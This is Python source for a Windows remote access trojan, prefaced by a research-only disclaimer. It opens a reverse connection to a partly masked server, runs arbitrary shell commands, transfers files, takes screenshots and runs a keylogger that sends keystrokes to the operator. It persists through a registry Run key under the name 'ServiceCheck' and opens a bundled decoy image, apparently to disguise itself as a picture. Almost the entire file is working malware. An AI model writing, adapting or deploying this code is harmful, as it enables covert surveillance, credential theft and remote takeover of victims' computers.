#!/usr/bin/python
# ⚠️ WARNING: This code is for cybersecurity RESEARCH and EDUCATIONAL purposes only.
# Do NOT use in unauthorized environments. Misuse may violate laws.

import subprocess
import socket
import json
import time
import os
import sys
import shutil
import base64
import requests
import ctypes
from mss import mss
import threading
import pynput.keyboard

ServerIP = "210.240.#.#"  # 已遮蔽
ServerPort = 54321
File_Location = os.environ["appdata"] + "\\lol.exe"
ImageFile = "\\nttu.png"
kl_file = 'lol.txt'
keys = ""


def process_keys(key):
    """處理鍵盤輸入"""
    global keys
    try:
        keys += str(key.char)
    except AttributeError:
        if key == key.space:
            keys += " "
        elif key == key.enter:
            key += "\n"
        else:
            keys = keys + " [" + str(key) + "] "


def writekeys():
    """將鍵盤輸入定期寫入檔案"""
    global keys
    with open(kl_file, "a") as klfile:
        klfile.write(keys)
        keys = ""
        klfile.close()
        timer = threading.Timer(5, writekeys)
        timer.start()


def kl_start():
    """啟動鍵盤側錄"""
    keyboard_listener = pynput.keyboard.Listener(on_press=process_keys)
    with keyboard_listener:
        writekeys()
        keyboard_listener.join()


def reliable_send(data):
    json_data = json.dumps(data)
    s.send(bytes(json_data, encoding="utf-8"))


def reliable_recv():
    json_data = bytearray(0)
    while True:
        try:
            json_data += s.recv(1024)
            return json.loads(json_data)
        except ValueError:
            continue


def connection():
    while True:
        try:
            s.connect((ServerIP, ServerPort))
            communication()
        except:
            time.sleep(5)
            continue


def communication():
    while True:
        command = reliable_recv()
        if command == "q":
            try:
                os.remove(kl_file)
            except:
                continue
            break

        elif command[:4] == "help":
            help_data = '''cd [path]
            download [filename]
            upload [filename]
            get [url]
            start [program]
            screenshot
            check
            keylog_start
            keylog_dump
            [cmd command]
            q'''
            reliable_send(help_data)

        elif command[:2] == "cd" and len(command) > 1:
            try:
                os.chdir(command[3:])
            except:
                continue

        elif command[:8] == "download":
            try:
                with open(command[9:], "rb") as file_down:
                    content = file_down.read()
                    reliable_send(base64.b64encode(content).decode("ascii"))
            except:
                reliable_send("[!!] Fail to download!")

        elif command[:6] == "upload":
            result = reliable_recv()
            if result[:4] != "[!!]":
                with open(command[7:], "wb") as file_up:
                    file_up.write(base64.b64decode(result))

        elif command[:3] == "get":
            try:
                url = command[4:]
                get_response = requests.get(url)
                file_name = url.split("/")[-1]
                with open(file_name, "wb") as out_file:
                    out_file.write(get_response.content)
                reliable_send("[+] File Downloaded!")
            except:
                reliable_send("[!!] Download Failed")

        elif command[:5] == "start":
            try:
                subprocess.Popen(command[6:], shell=True)
                reliable_send("[+] Program Started!")
            except:
                reliable_send("[!!] Program cannot start!!!")

        elif command[:10] == "screenshot":
            try:
                with mss() as screenshot:
                    screenshot.shot()
                with open("monitor-1.png", "rb") as ss:
                    reliable_send(base64.b64encode(ss.read()).decode("ascii"))
                os.remove("monitor-1.png")
            except:
                reliable_send("[!!] failed to take screenshot!")

        elif command[:5] == "check":
            try:
                os.listdir(os.sep.join([os.environ.get('SystemRoot', 'C:\\windows'), 'temp']))
                reliable_send("[+] Great, You have admin privileges")
            except:
                reliable_send("[!!] Sorry, you are not admin")

        elif command[:12] == "keylog_start":
            kl_thread = threading.Thread(target=kl_start)
            kl_thread.start()

        elif command[:11] == "keylog_dump":
            with open(kl_file, "r") as file_down:
                content = file_down.read()
                reliable_send(content)

        else:
            proc = subprocess.Popen(command, shell=True, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                    stdin=subprocess.PIPE)
            response = proc.stdout.read() + proc.stderr.read()
            reliable_send(response.decode('cp950'))


# 持久化機制
if not os.path.exists(File_Location):
    shutil.copyfile(sys.executable, File_Location)
    subprocess.call(
        'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v ServiceCheck /t REG_SZ /d "' + File_Location + '"',
        shell=True)

# 執行內建圖片
img = sys._MEIPASS + ImageFile
try:
    subprocess.Popen(img, shell=True)
except:
    pass

s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
connection()
s.close()
